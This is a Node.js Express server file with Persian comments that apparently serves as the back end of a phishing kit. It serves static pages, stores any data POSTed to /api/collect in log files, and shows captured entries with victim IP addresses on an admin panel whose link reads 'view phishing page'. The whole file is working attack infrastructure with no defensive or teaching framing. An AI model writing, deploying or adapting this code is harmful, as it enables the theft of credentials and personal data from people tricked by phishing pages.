// server.js
const express = require('express');
const fs = require('fs');
const path = require('path');
const app = express();
const port = 3000;

// برای دریافت داده‌های JSON
app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));

// سرو صفحات استاتیک
app.use(express.static('public'));

// ذخیره داده‌های دریافتی
app.post('/api/collect', (req, res) => {
    const data = req.body;
    const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
    const filename = `data_${timestamp}.json`;
    
    // ذخیره در فایل
    fs.writeFileSync(path.join(__dirname, 'logs', filename), JSON.stringify(data, null, 2));
    
    // همچنین به صورت لحظه‌ای در یک فایل جمع‌کننده ذخیره کن
    const logFile = path.join(__dirname, 'logs', 'all_data.jsonl');
    fs.appendFileSync(logFile, JSON.stringify(data) + '\n');
    
    console.log(`[+] Data received: ${filename}`);
    res.json({ status: 'success' });
});

// پنل مدیریت - مشاهده آخرین داده‌ها
app.get('/panel', (req, res) => {
    const logFile = path.join(__dirname, 'logs', 'all_data.jsonl');
    let latestData = [];
    
    if (fs.existsSync(logFile)) {
        const lines = fs.readFileSync(logFile, 'utf-8').split('\n').filter(Boolean);
        const lastLines = lines.slice(-20); // آخرین ۲۰ ورودی
        latestData = lastLines.map(line => JSON.parse(line));
    }
    
    res.send(`
        <!DOCTYPE html>
        <html>
        <head>
            <title>پنل مدیریت - داده‌های دریافتی</title>
            <meta charset="UTF-8">
            <style>
                body { font-family: monospace; background: #0a0a0a; color: #00ff00; padding: 20px; }
                pre { background: #1a1a1a; padding: 10px; border-radius: 5px; overflow: auto; max-height: 400px; }
                .data-entry { border-bottom: 1px solid #333; margin-bottom: 20px; }
                .timestamp { color: #ffff00; }
                .ip { color: #00ffff; }
            </style>
        </head>
        <body>
            <h1>👾 پنل مدیریت - داده‌های لحظه‌ای</h1>
            <p>تعداد ورودی‌ها: ${latestData.length}</p>
            ${latestData.map((entry, index) => `
                <div class="data-entry">
                    <p class="timestamp">[${new Date(entry.timestamp).toLocaleString()}]</p>
                    <p class="ip">IP: ${entry.ip || 'نامشخص'}</p>
                    <pre>${JSON.stringify(entry.data, null, 2)}</pre>
                </div>
            `).join('')}
            <p><a href="/" target="_blank">مشاهده صفحه فیشینگ</a></p>
        </body>
        </html>
    `);
});

// ایجاد پوشه logs اگر وجود ندارد
if (!fs.existsSync('logs')) {
    fs.mkdirSync('logs');
}

app.listen(port, () => {
    console.log(`[+] Server running at http://localhost:${port}`);
});